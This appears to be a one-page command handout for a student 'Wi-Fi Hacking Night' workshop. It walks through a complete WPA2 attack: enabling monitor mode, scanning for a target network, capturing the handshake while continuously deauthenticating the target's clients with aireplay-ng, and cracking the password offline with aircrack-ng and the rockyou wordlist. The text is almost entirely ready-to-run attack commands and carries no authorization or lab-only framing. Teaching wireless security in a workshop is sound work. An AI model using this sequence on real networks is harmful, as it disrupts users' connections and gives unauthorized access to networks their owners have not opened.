# CCSC Wi-Fi Hacking Night - Commands

## Verify Interfaces
`iwconfig`                # List wireless interfaces  
`iw list wlan0`           # Check adapter capabilities  

## Set Interface to Monitor Mode
`sudo airmon-ng check kill`   # Kill interfering processes  
`iwconfig`                    # Verify mode  
`sudo airmon-ng start wlan0`  # Enable monitor mode  
`iwconfig`                    # Confirm monitor mode  

## Discover Target Wi-Fi
`sudo airodump-ng wlan0mon`   # Scan networks  
# Save: ESSID, BSSID, Channel  

## Capture 4-Way Handshake
# Terminal 1 - capture packets  
`sudo airodump-ng -w capture -c <channel> -d <BSSID> wlan0mon`  

# Terminal 2 - deauth clients  
`sudo aireplay-ng --deauth 0 -a <BSSID> wlan0mon`  
# Stop with Ctrl+C after handshake is captured  

## Return to Managed Mode
`sudo airmon-ng stop wlan0mon`  
`iwconfig`                  # Verify managed mode  

## Crack WPA2 Password
# Extract wordlist (if not already extracted)  
`sudo gzip -d /usr/share/wordlists/rockyou.txt.gz`  

# Run aircrack-ng against capture file  
`aircrack-ng -w /usr/share/wordlists/rockyou.txt -b <BSSID> capture-01.cap`  

## Troubleshooting - Reset Adapter
`sudo airmon-ng stop wlan0`  
`sudo ifconfig wlan0 down`  
`sudo iwconfig wlan0 mode managed`  
`sudo ifconfig wlan0 up`  
`systemctl restart NetworkManager`    # Often fixes adapter state